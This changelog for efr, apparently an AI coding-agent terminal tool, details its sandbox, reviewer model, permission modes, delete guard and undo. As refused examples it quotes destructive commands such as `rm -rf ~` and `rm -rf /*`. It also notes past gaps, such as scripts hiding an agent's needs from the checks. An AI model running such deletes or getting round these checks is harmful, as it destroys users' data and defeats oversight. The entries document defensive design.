# Changelog

All notable changes to efr are in this file. The format follows
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and the versions follow
[Semantic Versioning](https://semver.org/). Before 1.0.0, a minor or patch version can
change behaviour.

Each release has its own section. The release workflow copies the section of the tag
into the GitHub release notes, and it stops when the section is missing.

## [Unreleased]

### Added

- efr knows gpt-6.3-astra. It is now the first OpenAI model and the default, as in
  Codex. Its window is 272k (up to 872k). gpt-6.2-sol had 500k, so when you did not
  set `[model] name`, efr compacts sooner. The phone now shows gpt-6.2-astra as a
  legacy model. efr does not offer the `persistent` level of gpt-6.3-astra: it is a
  mode of Codex, not an effort that efr can send.
- efrd warns in its log when it is a test build.
- A call with a write grant for a directory can no longer leave a new protected path
  there, such as `~/.config/autostart`. efr moves it to the quarantine.
- efr removes the scratch directory of a conversation with no activity for
  `snapshot.max_age_days` (30 days by default). The conversation, its history and the
  copies of the files that you attached stay.
- `efr status` warns when the scratch directories hold more than 5 GiB, and names the
  biggest one.
- The full form of a call shows how many earlier lines of its output it leaves out,
  such as `… 212 earlier lines`.
- `efr history --json` prints the daemon's answer for scripts.
- The status row, the row of a running command and the prompt corner say when another
  terminal runs a turn in the same project or folder.
- efr waits when Ghostty asks for clipboard access, and Esc gives up.
- An attachment that goes as a path says why, on its chip and to the model.
- The row of a new protected path in the quarantine says what the path does, such as
  `~/.config/autostart (a program in it runs at login)`.
- efrd holds a change of `projects.toml` that adds a project while a full turn runs,
  also from `efr project add`. Until you run `efr config reload`, efr uses the old
  projects, and `efr status` names `projects.toml`.
- `,copy` and `efr copy` copy the last answer to the clipboard as plain text, with no
  Markdown marks and no rows of work. efr writes it to the terminal (OSC 52). In tmux
  this needs `set -g set-clipboard on`, and efr says so when the option has another
  value.
- `efr models` marks the model that `,model` picked for this terminal with `+`.

### Changed

- Full mode asks no question and has no floors. It refuses a delete of your home
  directory, of `/` or of a directory above your home directory that the command line
  shows, such as `rm -rf ~` or `rm -rf /*`. Full mode no longer asks before sudo, a
  container, a cron entry, a write of `~/.zshrc`, a settings change or another
  delete, and it no longer denies secrets or efr's own files, so a command in full
  mode can read efr's stored keys and change `config.toml`. `efr undo`, the record,
  the gate `permissions.allow_full` and the limit for phone turns and job notice
  turns stay. sudo asks for your password.
- In full mode efr also reads each variable and each substitution of a delete line as
  empty, and refuses the line when that reading deletes such a directory, such as
  `rm -rf "$X"/*` or `cd $BUILD && rm -rf *`. The model then writes the path with no
  variable.
- The row of a refused call shows its command muted.
- What full mode still refuses, besides those deletes: a rule of yours that denies; a
  rule of yours that asks (full mode asks no question, so it is a refusal); and, in a
  background job, a program that outlives the job and sudo. In full mode a rule also
  reads the command behind `sudo`, `if`, `then` and one level of `sh -c` or `eval`,
  so `deny git push` refuses `sudo git push` and `if x; then git push; fi`.
- The delete guard of `auto` and full mode also reads `${HOME:?}` and the other forms
  that keep the value of `$HOME` or `$PWD`, `` `pwd` ``, a plain `rm` behind `xargs`
  of what `find ~` prints, a wrapper behind `find -exec`, `builtin cd`, `chdir`,
  the dir option of `env -C`, `sudo -D` and `run0 -D` (also after other options, as
  in `sudo -u root -D / ...`), and a `find -path` pattern that matches each path.
- A command or a file tool of a full turn can now write `config.toml`. A change that
  loosens permissions stays held until you run `efr config reload`, also when the turn
  ends before efrd reads the change.
- 3 refused deletes in a row stop the turn, in `auto` and in full mode. The row of a
  refused delete says what it deletes.
- The permission mode stays with the conversation. `,resume` in another terminal gives
  that terminal the conversation's mode, also `full`. A new terminal that continues a
  conversation with no `,resume` takes its mode too, but at most `auto`. When the
  conversation's mode is `full`, the turn says so: `this turn runs as auto: full mode
  needs ,mode full in this terminal`. `,mode default` ends the mode of the
  conversation. `efr send --mode <mode>` is for one prompt, and `--mode default` (or
  `EFR_MODE=default`) runs that prompt in the mode of `config.toml`.
- The pick-up row names the mode of the turn when the corner shows another one, such
  as `↪ picked up "fix the proxy test" in app (25 min ago) · runs as cautious · ,new
  starts fresh`. In a narrow window the row drops the age, then the project, then
  `starts fresh`, and then cuts the title in its middle.
- `efr send --conversation` takes the start of an id.
- Files in the turn's scratch directory are no longer in the changes row, in
  `efr diff` or in `efr undo`.
- The changes row, `efr diff` and `efr undo` take only the files that a call of the
  turn changed. A file that another program saved in the project between the calls of
  the turn is not counted, and `efr undo` never removes or reverts it, also with
  `--force`. The end of the turn names such files in a row of their own:
  `1 file changed by another program · docs/shot.png · efr undo leaves it`.
- An interrupted call's files are in the turn's changes, and `efr undo` reverts them
  with no `--force`. The same is true for a call whose snapshot after it failed.
- `efr undo` takes back each file of a turn that changed more than 5000 files. Before,
  the files after the first 5000 needed `--force`.
- `efr undo` skips a file that a call and another program both changed during the
  turn, and a file that only a background job of the turn changed. The row of each
  such file says `changed by a job or another program; --force reverts it`, and
  `efr undo` without `--force` counts it as a path that only `--force` acts on.
  `--force` reverts it, and the undo trash keeps its bytes. This is also true for a
  file that another program saved right before a file tool of the turn edits it.
- The end row of a turn that only moved git refs names them, in the form of the
  changes row: `2 refs moved  main, tag v0.0.17 · efr undo reverts them`.
- `__pycache__`, `.pytest_cache` and `node_modules/.cache` are left out of the
  snapshots in every project. Each project takes one full snapshot after the update.
- The changes row no longer says `efr undo reverts it` for a path that needs `efr
  undo --force`. A muted row names such paths, and the changes row says how many
  paths plain `efr undo` reverts.
- At a narrow width the changes row keeps its first names and counts the rest.
- `efr history -v` says `home copy before a call` for a copy of a directory in the
  home directory.
- The row of a call that failed in under 0.1 s shows no time.
- The status row says `reviewer checks`, and the allow row starts with `reviewer
  allowed`. At 60 columns it keeps the path that efr opened.
- The `sandbox:` row of a call with a bus view or a network view stands under the
  call, names the view, and shows in `efr history -v` too.
- A refused line of several commands shows the short reason `one command only` when
  the long one does not fit.
- At a narrow width the row of a refused delete cuts its command in its middle first.
  Then it drops the parenthesis (`deletes ~`), then it keeps only the program of the
  command (`$ sudo…`), and last it says `if empty` for the names.
- After Ctrl+C the row of the stopped call stays, marked `interrupted`, with what it
  changed, such as `interrupted · 2s · deleted 212 files`. The changes row and the
  end row follow. When the end of the turn does not come within 3 s, or at a second
  Ctrl+C, efr shows the row without what it changed and ends as before.
- Job notices are rows in the lane with a mark of how the job ended. The time reads
  `4m 12s`. `efr jobs stop` at a prompt shows the row of the end once. Before, the
  next prompt showed it again. Above it stands the row of the lines of a watch that
  went into the end.
- In the live view the row of a job stands before or after an answer, never inside
  it.
- The turn of a job notice shows above a waiting prompt in the form of a turn, with
  rendered Markdown, not as one cut line. Its first row names the jobs and the title
  of the conversation: `↪ job j1 (CPU monitor): a job notice started this turn (not
  your input)`. A long answer shows its first rows and `… 5 more rows · ,last shows
  all`. Above it stand the rows of the lines of a watch that started it, such as
  `↳ job j5 matched: error: worker 2 exited`.
- The question, the job row and the phone strip for a new protected folder name the
  folder, not "git settings".
- When you click Deny in the clipboard dialog of Ghostty, the paste stays on, and the
  line says how to allow the read for good. Only `clipboard-read = deny` turns the
  paste off for the shell.
- The `@` row of a prompt is muted. When a file has a reason, each file gets its own
  row. A row that is too wide breaks only between two files, or before `as a path`,
  and goes on 2 columns in. A broken image shows the kind `image`, not `file`.
- In full mode the row of a refused delete names the variable whose empty value makes
  the delete, such as `deletes / if $BUILD is empty`. `"$HOME/$SUB"` reads as your
  home directory: `deletes ~ if $SUB is empty`.
- A held job notice says which hourly limit held it and its number, such as `the
  hourly limit of all conversations (12) is reached` or `this conversation reached its
  6 notice turns this hour`. The desktop notice names the limit too.
- A watch whose batch repeats the last reading spends no notice. efr reads two batches
  as the same when only their clock times and dates differ. The next notice tells the
  model how many batches repeated.
- The reviewer gets one more ask after an answer that efr cannot read, as after an
  empty reason. A category or a reason over efr's limit is cut, and the verdict holds.
  `efr history --verbose` says why a model was skipped, such as `not JSON`, `wrong
  members` or `too long`, not `parse error`.
- In `efr models` the marks are bold, and the window and the efforts are muted, except
  the default effort.
- `efr config reload` and the commands that change the config say
  `config.toml and projects.toml reloaded; new turns use them`. A reload applies both
  files, also a held change of `projects.toml`.

### Fixed

- `efr undo` says `1 left as it is` for one path that it skipped, not `1 left as they
  are`.
- ssh to a host that your allow list has on port 22 works when the call declares the
  host. Before, the proxy cut it. The call still gets the strict review. A host that
  the list has with `private = true` gets the whole network for that call.
- A failed call no longer leaves an empty file where its command wanted to make a
  directory. efr removes the empty file that it made for `needs.write` when the call
  fails or does not start, if nothing changed it. An interrupted call keeps it. A
  directory that efr made stays after a failed call, and the model reads that `mkdir`
  of it needs `-p`.
- A call that needs a desktop or a session bus that the machine does not have fails at
  once with the reason, before a review.
- A call that changes your home dir no longer names the `.git` dir of each project in
  it as `changed ... efr undo cannot revert it (no copy)`. efr names such a dir only
  when the call removes or replaces it.
- The note of a failed call and the start answer of a job name a project that the call
  could write.
- The snapshot stores of the scratch directories are removed at the first start after
  the update.
- The row of a file tool shows a scratch file as `$SCRATCH/...`.
- `efr history` shows the row of what `efr undo` does not cover, such as `not covered:
  tools (job j1 runs)`, below the changes row too. Before, only the live view showed it
  there.
- `efr history` shows the reason of a failed turn and its fix under the failed row, as
  the live view does, such as `efr login anthropic` for an expired login.
- A long dim line of `efr history -v` and `,last`, such as a reason of the reviewer,
  and the sandbox line of the full view no longer fill the last column of the window
  when they wrap.
- The live view and `efr history` show the same end rows for a turn whose files only
  a job changed, and the same time for a call that the reviewer allowed.
- `efr history` shows no undo hint for a turn that `efr undo` already reverted.
- After Ctrl+Z and `fg` no old live zone stays on the screen.
- A row of a big delete counts every file: `deleted 1 812 files`.
- A read outside a project with the home directory as cwd shows its path from `~`.
- A paste of an image that Ghostty sends no data for says so. Before, efr said that
  the clipboard had no image and no text.
- A job that wrote in a project and ended in its turn is named in the not-covered row:
  `(job j1 wrote in it)`. Before, the row said `(a call did not finish)`. A job that
  wrote nothing in the project and ended in its turn now leaves no not-covered row.
- The undo preview leaves out ignored files of another program, such as the output of
  a build. It now lists the files that the muted row of the turn counts.
- A command that prints a part of a line and then works no longer reads as a wait for
  input.
- `efr shell` no longer says that the hidden shell is free while a call of the turn
  runs in it.
- `efr conversation delete` no longer names a terminal that is gone.
- An exit row of `efr history -v` says `missing` for a socket, a device or a hidden
  path that does not exist. Before, it said `exists`.
- In Rex, efr counts widths by grapheme cluster, as Rex draws them, so rows with an
  emoji line up (#36).

## [0.0.16] - 2026-12-09

### Added

- The `shell` tool takes a `purpose`. A long command shows by its purpose.
- Ctrl+O while a turn runs shows the newest folded row in full in the live zone. A
  second Ctrl+O folds it again. Nothing of it goes to the scrollback. The calls take
  at most half of the screen. When they do not fit, their last rows show under
  `… n more rows · ,last shows all`.
- `render.calls = "full"` shows each call in full, with no fold.
- `,last` and `efr history --last` show the last turn. `,last` shows its work in full.
  It leaves out the rows that only record a call: the snapshots, the needs of a call
  and the record of an exit. `efr history -v` shows them. Ctrl+O on an empty line runs
  `,last`.
- One new protocol event, `thought_ended`, and the members `proof`, `quiet` and
  `uncounted`. An older client skips them.
- A wrapped command of the full form links to a file with the whole command in
  `$XDG_RUNTIME_DIR/efr/calls/`.

### Changed

- The work of a turn stands 2 columns in, dim. A long command shows by its purpose or
  its programs, with the cut command under it.
- The done row shows the time and the context. `efr history -v` shows the tokens.
- Calls that changed nothing fold into one row, such as `✓ 3 checks  ...`. efr folds a
  call only when its sandbox, its snapshot and the state of the git dir prove that
  nothing changed. A call with a view (`needs.view`), such as `systemctl --user
  status`, can fold. A call with a socket, a whole bus or the network does not fold.
- A probe such as `rg` or `test` that fails with a silent stderr is no error row. Its
  exit code shows in the fold. An error of zsh, such as a glob that matches nothing,
  is never silent, also after `2>/dev/null`.
- A call that changed files names them on its own row. A file of the project shows its
  base name. A file outside the project shows its path, with `~` for your home
  directory, such as `new ~/.config/imv/config +6`. A row that is too wide drops whole
  files, so each file keeps its counts. When the first file does not fit, its path is
  cut in its middle and keeps the file name, such as `new ~/…/imv.desktop +6`. Only
  the first edit of a file in a turn shows its lines.
- `render.diff_lines` and `render.diff_lines_long` have no effect: a diff shows 4
  changed lines when that saves 2 rows or more, else all lines.
- The last lines of an error are dim, and a long line keeps its end. A refusal is the
  row of its call, such as `refused · network` or `refused · write ~/…/imv.desktop`.
  An allow of the reviewer is one row,
  `✓ allowed · write ~/.zshrc · reviewer`. When efr opens another path than the call
  asked for, such as the nearest directory that exists, the row names both:
  `✓ allowed · write ~/.config (for ~/.config/imv/config) · reviewer`. A narrow row
  cuts the path that efr opens first. `efr history -v` shows the reason. A call that
  you moved to a job names the output file of the job.
- A question and your answer stay as two rows, `?` and `›`.
- The answer starts with `●` at column 0. A text of the model before a call is one dim
  row. The turn shows no reasoning row. While the model thinks, the status row says
  `thinking`, with no title and no words of the reasoning, and the live zone does not
  change its height.
- A code block in the answer has no row above it that names its language or its file,
  such as `sh`. This is so in the turn and in `efr history`. With `NO_COLOR` the fences
  of the block still show.
- The status row and a running call stand 2 columns in. A running long command shows
  its command under its label, in 4 rows at most. A blank row stands under your
  prompt line from the first frame, and one above the input row.
- The hint of the input row ends with `ctrl+o all`. When the row is too narrow for all
  the keys, the hint removes `tab queue`, then `enter steer`, then `esc interrupt`,
  then `ctrl+b background`, so `ctrl+o all` stays. Before, a narrow row cut the end of
  the hint. While Ctrl+O shows the calls in full, the hint ends with `ctrl+o less`.
- `efr history -v` shows whole commands, output lines, diffs and the thought rows.
- `efr history` shows a turn as the turn showed it, without the diffs and the output
  lines: folded calls, lane notes and the answer with `●`.
- The end of a turn names the changed files, such as `3 files changed  +11 -2  a, b,
  ~/.config/imv/config`. `efr undo reverts them` shows when a shell call changed a
  file. A changed file in your home directory counts too, and shows its `~` path. A
  row that is too wide cuts such a path in its middle first, then drops the names.
- A row of work wider than the window ends with `…`, also the `↪` and `⇄` rows at the
  start of a turn. A call that went well shows its time from 2 s.
- In a sandboxed call that ends in a probe such as `rg`, stderr is a pipe, so
  `[[ -t 2 ]]` is false. The text on the terminal is the same.
- The `sandbox:` row at the end of a turn shows only with `render.calls = "full"` and
  through a pipe. On a terminal it wraps at its words in the lane.
- On a terminal the head row of `efr history` is one row: a long title is cut after a
  whole word.
- A long dim row of `efr history` wraps at its words, 2 columns in.

## [0.0.15] - 2026-12-07

### Added

- `efr project rename NAME [PATH]` gives a project a new name, and the prompt corner
  shows it at once. Without PATH, it renames the project that you are in.
- `efr project icon 🍳 [PATH]` gives a project an icon, which the prompt corner shows
  in place of its name; `--clear` takes it away.
- efr knows OpenAI's GPT-6.2-Sol, GPT-6.2-Astra and GPT-6.1 Terra. With an OpenAI API
  key you can now pick them, and GPT-6.2-Sol is the default when your config names no
  model. With the ChatGPT plan, efr already read new models from the plan's own list.

### Changed

- In `auto`, efr no longer reads a command line to find what the command needs. Each
  command runs in the sandbox. It gets more only when the agent names it in `needs`, and
  the reviewer judges each need. Before, efr read needs such as a host, a write or `sudo`
  from the text of the line, and a script hid them.
- Only `needs.outside` runs a command outside the sandbox: alone in the line, and never
  as a background job. Before, a write to a new file in your home directory or the docker
  socket also ran the whole line outside the sandbox.
- The agent can name three more needs: `network` (the whole network, for `ping` and other
  tools that do not use the proxy), `view` (read-only views of your network, mounts and
  buses, with no review) and `desktop`.
- A need that efr cannot use, such as a word that is no host, is an error now. Before, efr
  dropped it and ran the command.
- Your `ask` and `deny` rules also read the paths that the agent names in `needs.write`,
  `needs.unmask` and `needs.sockets`. Before, they read only the paths of the command
  line.
- When the reviewer refuses a call, the agent reads which need it refused, and can ask
  again with a narrower need.
- When a contained command tries to reach the network outside the proxy, efr tells the
  agent, also when the command hides the error. A background job answers after at most 2
  seconds with what the sandbox refused it, and the agent gets one notice when that
  happens later.
- `ss`, `ip`, `df`, `findmnt` and the read forms of `systemctl` show your machine only
  when the agent asks with `needs.view`.
- efr refuses a delete of your home directory and of other large trees in `auto` before
  any review, also in a command outside the sandbox.
- In `auto`, efr refuses a command with `sudo` and no `needs.outside` at once, and the
  agent reads that it must name `needs.outside`. Before, efr found `sudo` in the line
  and gave it to the reviewer.
- With `sandbox.write_projects = "named"`, a call writes the registered project of the
  hidden shell's directory and a project that `needs.write` names. Before, efr read the
  projects from the paths of the line.
- The kernel counts each send of a contained command that finds no route, and efr reads
  that count, so a name lookup and `ping` count too, also with a stub resolver on
  loopback. A failed command now names the grants that it really had, and a `df` or
  `findmnt` that showed the mounts of the sandbox says so. Each watch notice and the end
  notice of a job say how often the job tried to reach the network outside the proxy.
  npm's update notifier goes off with `sandbox.offline_hints`.
- Full mode no longer reads hosts, uploads, buses or deletes from a command line. It
  asks before `sudo` and the like, before a fixed list of programs that give more
  rights or make a change that runs later (such as `docker`, `yay`, `systemctl restart`,
  `crontab -e`, `systemd-run`, linger), and before a write of a file that runs code
  later. It records each declared write outside the project and copies the file first,
  as before. A delete inside the project runs with no question, because `efr undo`
  brings it back; the guard of `~`, `/` and the other large trees stays.
- In manual and cautious, a background job is still refused when it runs a program as
  another user, writes a file that runs code later, or starts something that outlives
  the job (`docker run`, `systemd-run`, `systemctl --user start`, `crontab`, `at`,
  linger). A desktop program that types, a bus or a masked file no longer refuses a
  job there; you approve each such job.
- `sed -i` and `dd of=` now count as writes of their files in every mode, so efr's
  config stays closed to them also in full mode.
- In `auto` under the proxy, `ssh`, `scp`, `rsync` and git over ssh reach only the host
  and port that the agent names, such as `needs.hosts github.com:22`. The proxy carries
  one tunnel to that host, and a `ProxyCommand` of efr in the call's ssh config sends ssh
  through it. Before, such a need opened the whole network, and the reviewer often
  refused it as too wide.
- In `auto`, `needs.write` of a file opens only that file, in every directory. A new
  file is made empty before the command runs. A program that replaces the file with a
  rename, such as `sed -i`, needs the directory. Before, a named file outside a shared
  directory opened the whole directory around it. When the named path is a link, the
  review and the question name the path behind it.
- In `auto`, `needs.view network` beside `needs.network` is no error. The whole network
  shows all that the view shows, so efr drops the view and tells the agent. Before, efr
  refused the call.
- A background job can now unmask the `.env` file of your project, such as for a dev
  server. It needs your clear request to run that server or tool, and the line must
  hold one command. Every other login still cannot run as a job.
- A masked project `.env` file now reads as one comment line of efr in the sandbox, in
  place of an empty file, so the agent does not report the file as empty. A login file
  still reads as empty.
- A command outside the sandbox, or one that gets a login, may now name `$SCRATCH`,
  such as `bash $SCRATCH/fix.sh`. efr sets it to the conversation's scratch dir, keeps
  it read-only outside the sandbox, and checks the real path behind it as it checks a
  path that is written out. Every other variable is still refused in such a line.
- In `auto`, `needs.unmask` of a folder that holds hidden files but is not hidden
  itself, such as `~/.config/gh`, is an error that names the hidden files. Before, the
  grant opened nothing, and the agent said that gh was not logged in. The agent now
  reads that gh needs `hosts api.github.com`, `unmask ~/.config/gh/hosts.yml` and
  `keyring`.
- Outside `full`, a Claude model reads that its web tool opens only pages that its own
  search found, so it uses `curl` for a URL that you type. Before, it tried the web tool
  first, which refused the page. An OpenAI model does not get this line, because its
  web tool opens any URL.
- The reviewer now has an example of a deny, and its category says what is wrong. A
  line that did not run never shows "fits the request": when a rule of efr refuses the
  line, the category names that rule.
- In `auto`, the agent reads that the default list of the proxy has GitHub's web, raw
  and release hosts but not `api.github.com`, so a `curl` of the GitHub API names that
  host on the first call. Before, the agent often tried the API with no need, and the proxy
  blocked it.
- The agent reads that a new file of `needs.write` is there, empty, when the command
  starts, so it does not use a copy that keeps a file that is there, such as `cp -n`,
  and it tests with `[ -s file ]` for a file that was there before. Before, such a copy
  skipped the file.
- The agent reads that `nmcli` needs the whole system bus and `iw` the whole network,
  and the reviewer lets a read with `nmcli` that shows no secret use the whole system
  bus. A read that shows a Wi-Fi password, such as `nmcli -s`, is not such a read.
  Before, a question about your Wi-Fi took up to four calls.
- The reviewer allows the network need of a script run that your newest message asks
  for, such as the whole network for `run ./check-net.sh`, also when you did not say
  which hosts the script reaches. Each other need of that run keeps its own rule.
  Before, the reviewer could refuse the network need because it cannot read the script.
- The agent keeps the time limit of a job to the time that you name plus at most 1
  minute, with no time for setup, and for a job with needs the reviewer checks it. When
  you name no time and the agent knows how long the script runs, it uses that time plus
  at most 1 minute. The agent keeps the default for work with no end of its own, such as
  a server, and for work whose run time it cannot know, such as a build.
- When nobody can type a sudo password, the agent runs the same read without sudo
  when one exists, such as `journalctl` as you, and says what it does not show.
- The agent runs `sudo` only when your request needs root: you name sudo, or you ask
  for a change or a read that only root can do. It does not add a sudo read as a
  fallback. When docker does not run, or an extra read fails without root, it tells
  you the cause and gives you the sudo command. Before, it could add a sudo read that
  you did not ask for, and the turn waited for a password.

### Removed

- The review of a delete inside the write roots. `efr undo` brings the files back.
  `sandbox.ask_destructive` has no effect. With `undo.enabled = false`, nothing brings
  them back, and efr warns you.
- The named route and the undo of a unit link, a crontab or a linger change that a shell
  command makes in `auto`.

### Fixed

- A script that a job runs no longer gives false results in silence when it needs the
  network: the agent names the need, or efr tells it at the first refused send.
- A change of `projects.toml` by hand now shows in the prompt corner when efrd
  reloads: soon after you save the file, or at once with `efr config reload`. Before,
  the corner showed it only after your next prompt or a restart of efrd.
- A call whose needs break a rule now shows why it did not run, such as
  `refused · needs.reason is missing`, in the live view and in `efr history`. Before, it
  showed only `failed`. A need that efr cannot use shows its reason the same way.
  `efr history --verbose` also names the needs of each shell call, such as
  `needs: network, view network`.
- A question or a review line about the docker socket names the socket. Before, it
  named the first program of the line, such as `timeout`, and said that you may need to
  type your password. The phone app shows the same words. `efr history --verbose`
  names its kind `root socket`, not `privilege`, also in the earlier exits of a later
  record of the turn.
- A command that prints a row with no words, such as the hop ` 2:  ` of a silent
  `tracepath`, no longer reads as a question after half a second. A row that stays
  unfinished and quiet for 3 seconds can still show as a command that waits for your
  input.
- The reviewer now reads that a message such as "what is in my .env" names the
  project's `.env` file.
- In `auto`, a `sudo` line that writes into `$SCRATCH` now goes to the reviewer, as
  every other `sudo` line does. Before, efr asked you, and the turn waited when you
  were away.
- When the last view of a turn closes while a `sudo` command waits for a password, efr
  stops the command, so the agent's next command runs. Before, the command could stay
  in the hidden shell, and the agent's next command failed at once.

### Security

- efr now uses url 2.5.9, which fixes RUSTSEC-2026-0592: a URL with many nested
  `blob:` prefixes could overflow the stack.
- efr now uses serde_json 1.0.157, which fixes RUSTSEC-2026-0649 (a `RawValue` read
  from a map could hold more than one JSON value) and RUSTSEC-2026-0650 (a crafted
  input could pass the nesting limit and overflow the stack).

## [0.0.14] - 2026-11-20

### Changed

- With a Claude API key, Claude Sonnet 5.5 reviews each action that leaves the `auto`
  sandbox, not Claude Haiku 5.5. In real runs, Haiku refused grants that a command
  needs. `classifier.model` still picks another model.

### Fixed

- A job that the agent starts in a job notice turn now tells the agent when it ends,
  in one more job notice turn, so the agent can report the result or the failure to
  you. Before, the agent never heard of the end. A job of that second turn still waits
  for your next prompt, and the agent now knows this, so it does not promise you a
  report that never comes.
- In `auto`, a `>` or `<` in arithmetic, such as `(( p > 90 ))` or `$(( i > 1 ))`, or
  in a `[[ a > b ]]` condition, is no longer read as a write to a file. Before, efr
  asked for a write of `./90`, and a yes made an empty file `90`.
- After `cd DIR &&` with one absolute or home directory, efr now reads the paths of the
  commands that follow in `DIR` alone. Before, `cd ~/p/app && chmod +x run.sh` also
  asked for a write of `run.sh` in the directory where the hidden shell stood before,
  such as `/sys/class/hwmon/hwmon5`.
- The mode of `chmod`, such as `+x` in `chmod +x run.sh`, is no longer read as a file
  that the command writes.
- In `auto`, the value of an option of `ping`, `traceroute`, `tracepath` or `mtr`, such
  as the interval of `ping -i 0.2`, is no longer read as the host that the command
  reaches.
- Rows that efr wrote no longer break apart when you make the window narrower. efr
  writes each paragraph, heading, list item and quote of a reply as one line, and the
  terminal wraps it again at the new width; a copy of a paragraph is one line. The
  background of a code row and of a changed row of a diff ends 1 column after the
  text, not at the edge of the window, and a long row of a diff wraps with its
  background, with no `↩` cut. A long command, a note, an end line and efr's other
  finished rows are one row each, with no `\` cut. The rows that efr draws again (the
  status row, a running call, the input row, a question that waits) still fit the
  window. The prompt corner stays at the right edge, so an old prompt line still
  wraps in a narrower window.

## [0.0.13] - 2026-11-19

### Added

- efrd can show the log of libghostty-vt, the terminal core that reads the output of
  your shell: set `EFR_LOG=info,libghostty=debug`. When libghostty-vt fails in a way
  that it does not handle, efrd logs one warning for that screen.
- The model sees an image file that it reads with `read_file` (PNG, JPEG, GIF, WebP),
  when the model reads images. Each other model gets the path of the file.
- Attach files to a prompt with `@path` in a `,` line, such as `, why is the header cut
  off in @docs/shot.png`, or with the plus button of the phone (Photo Library, Take
  Photo, Choose File). Images and PDFs go to a model that reads them; each other file
  goes as a path. Each file gets a copy in `$SCRATCH/attachments`, which a contained
  call can read but not write. `[attachments]` sets the limits. zsh shows an `@path`
  that names a file in the accent colour, and Tab after `@` completes a file name. A
  row at the start of the turn names each file with its kind and its size, and its
  name links to the copy of the file; `efr history` shows the row too. A row tells you
  when efr stops to send a file as content. A prompt that names a file that cannot
  attach does not go, and a note tells you why. A client uploads each file in chunks
  with `attachment.put` and names the uploads in `prompt.send`.
- `,context` and a manual compaction count the attachments that go to the model as
  content. `,context` shows them as the part `attachments`, after the prompts, and
  names an attachment in its largest items.
- In Ghostty 1.4, a paste of an image into a `,` line attaches it: the line gets an
  `@` word with the path of a file, and the prompt names the image `@paste-1.png`.
  Text that you paste goes into the line as before; text over 16 KiB goes as a file.
  `attachments.paste` turns it on or off.
- Push notifications on the phone when you are away and something needs you, such as
  a question that waits, and at the end of a long turn that the phone started (the
  Notifications switch, `presence.push`, `efr push test`). The notices go through the
  Expo push service. `efr device list` shows `push on` for a phone that has push on.
- Voice input on the phone: speech becomes text in the draft, on the iPhone (iOS 26).
  No audio leaves the iPhone.

### Changed

- efr makes large PNG and JPEG images smaller and removes EXIF, GPS, C2PA and comment
  data, and each byte after the image, from PNG, JPEG, GIF and WebP images before a
  model gets them. A GIF keeps its first frame. A broken image goes as a path. If a
  provider refuses an image, efr sends the request again with its path, and when that
  request gets an answer, later requests send the path too.
- efrd reads the output of your shell with libghostty-vt 1.0.1. It has fixes for the
  scrollback after a resize, for prompts after a resize and for a scrollback line
  limit that was slow. A build from source still needs Zig 0.17.0.
- efrd uses less memory for each conversation with a hidden shell. 1 second after
  the last output, the screen of the shell compresses its old scrollback: a full
  scrollback of 5000 lines at 160 columns now takes about 0.51 MiB, not 6.44 MiB.
- efrd turns the output of a command that moves the cursor, such as a progress display
  that draws itself again, into text in about half the time. Before, it read the rows
  of each full screen only to learn that the screen was full.
- With libghostty-vt, efrd gets that text 3.5 to 4 times faster: the formatter of
  libghostty-vt gives all of it in one call, and efrd no longer reads it cell by cell.
  At a few rare points where a line wraps, a space can now be there or not be there.
- The release build makes efrd about 1.1 MB smaller: efrd now builds in a cargo run of
  its own, so the regex features of the syntax colours of efr stay out of it.

### Fixed

- The hidden shell no longer says that it can show Kitty graphics or custom glyphs.
  Before, it answered the support queries of both protocols, so a program could send
  images that nobody saw, and efrd kept up to 10 MB of them for each screen. One APC
  string now takes at most 8 KiB of memory, not 65 MiB.
- A long terminal image or control string in the output of a command no longer
  reaches the model as text. A cut output shows one count of all the bytes that efr
  left out, not only the bytes of the last cut. A command that prints shell marks,
  such as a nested shell, no longer ends its call early.
- With the vt100 screen, a full reset (`ESC c`) clears the title of the hidden shell,
  as it does with libghostty-vt.
- The desktop notice at the end of a turn no longer counts the time that the turn
  waited for your answer to a card.
- A late reply of the terminal, such as a clipboard reply, no longer puts its text into
  the input row of a turn.
- The Face ID unlock of the phone app asks for your face again, not for the passcode
  of the iPhone. The app had lost the Face ID text that iOS needs.

## [0.0.12] - 2026-11-18

### Added

- The model can monitor a log, a build, a test run or a deploy: it starts a background
  job with a `watch` pattern and ends its turn. Lines of the job that match the
  pattern within 1 second reach the model as one notice of at most 20 lines (the first
  10 and the last 10). A watch gives 3 notices by default and 10 at most. Lines that
  match just before the job ends go into the notice of its end, so a burst and an exit
  start one wake turn. The turn view and `efr history` show a batch as one row, such
  as `job j3 matched 20 lines (19 not shown): <first line>`.
- efr sends a desktop notice through the terminal (OSC 777, `[notify]`) when a
  question or an answer line waited 10 seconds and you typed no key, and when a turn
  that took at least `notify.after_secs` (30) ends: `app: done in 4m 12s` or
  `app: failed after 1m 3s`. An interrupted turn sends none, and no notice goes out
  within 10 seconds after a key, such as the answer to a card. `notify.terminal = "auto"`
  sends it only in Ghostty and never through tmux, GNU screen or zellij. Leave
  Ghostty's `notify-on-command-finish` at `never` for efr, or you get two notices at
  the end of a turn.
- The notices of efrd now show above a waiting zsh prompt at once, and the text that
  you typed stays. Before, they waited for your next Enter. A notice that needs you,
  such as a question, the end of a job notice turn or job notices that wait at the
  wake limit, also sends a desktop notice through the same `notify.terminal` rule.
- The model can ask you a question with 2 to 4 options (the tool `ask_user`). Press a
  digit to pick an option, `t` to type an answer of your own, or Esc to skip. The
  phone app can answer too: tap the strip or the row of the question, then pick an
  option in the action sheet, skip, or type an answer in the composer. An answer is
  information for the model: it approves nothing, and efr never reads it as your
  message for its own rules. While nobody who can answer follows the conversation, the
  question waits `presence.away_wait_secs` (300 s), and then the model goes on with a
  choice that is safe and easy to undo. `conversation.ask_user = false` turns the tool
  off. `efr search` and the search of the phone find the question, its option labels
  and an answer that you typed.
- `efr history --list` and the conversations sheet of the phone app show who must act:
  "needs approval", "needs an answer", "answer in the terminal", "running" and
  "failed". The sheet shows a banner when a machine is offline, with the age of the
  rows that the phone keeps, such as `homelab offline · rows from 2h ago`, and its
  times move once a minute. The strip of the phone for another conversation says what
  it waits for: "Approval waiting", "Question waiting", "Answer in the terminal", or a
  count such as "3 conversations need you".

### Changed

- A watch of a job counts notices, not lines. `jobs.max_wakes_per_watch` is 10 by
  default (it was 3), and a watch that names no `max_wakes` gives 3 notices (it was 1).
  After the last notice the job runs on until it ends or its time limit passes, and
  the notice of its end always comes.
- The first start of efrd after the update rebuilds the lists from the log once.
- A question of the model in a terminal that does not follow the turn leaves a notice
